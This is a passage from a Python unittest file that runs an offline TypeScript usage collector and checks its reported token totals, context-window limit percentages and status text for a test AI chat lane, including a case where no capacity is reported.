             os.path.join(repo, "tests", "collector-offline.ts"),
             os.path.join(repo, "collector.ts"), "--id", "bg"],
            capture_output=True, text=True, timeout=180, env=env)
        self.assertEqual(out.returncode, 0, out.stderr)
        frames = [json.loads(line) for line in
                  out.stdout.splitlines() if line.strip()]
        snapshot = json.loads("".join(
            f.get("data", "") for f in frames
            if f.get("type") == "chunk"))
        row = snapshot["ai"]["usage"]["somacomarchy-ryd"]
        self.assertEqual(row["name"], "RYD chat")
        self.assertTrue(row["hasTokenData"])
        self.assertEqual(row["models"][0]["id"], "fake-model-1")
        self.assertEqual(row["models"][0]["lifetimeTokens"], 1000)
        self.assertEqual(row["models"][0]["todayTokens"], 1000)
        self.assertEqual(len(row["limits"]), 1)
        limit = row["limits"][0]
        self.assertEqual(limit["label"], "WINDOW · fake-model-1")
        self.assertAlmostEqual(limit["percent"], pest / 4096,
                               places=3)
        self.assertEqual(row["usageStatusText"],
                         proj["usageStatusText"])
        self.assertIn("of 4,096 window", row["usageStatusText"])


class InfomarchyNoWindowCase(InfomarchyUsageCase):
    """The plain lane reports no capacity: the projection
    keeps the totals-only shape — no window meter, no
    pressure in the receipt or the status text."""

    handler = UsageTessera

    def test_no_window_no_pressure(self):
        self.seat_tracker()
        events = self.ask("what needs me?")
        done = events[-1]
        self.assertIsNone(done["budget"]["capacity"])
        receipt = done["infomarchy"]
        self.assertTrue(receipt["written"], receipt)
        self.assertNotIn("pressure", receipt)
        proj = self.projection()
        self.assertEqual(proj["limits"], [])
        self.assertEqual(
            proj["usageStatusText"],
            "local session totals from the Tessera lane; "
            "not subscription limits")


if __name__ == "__main__":
    unittest.main()
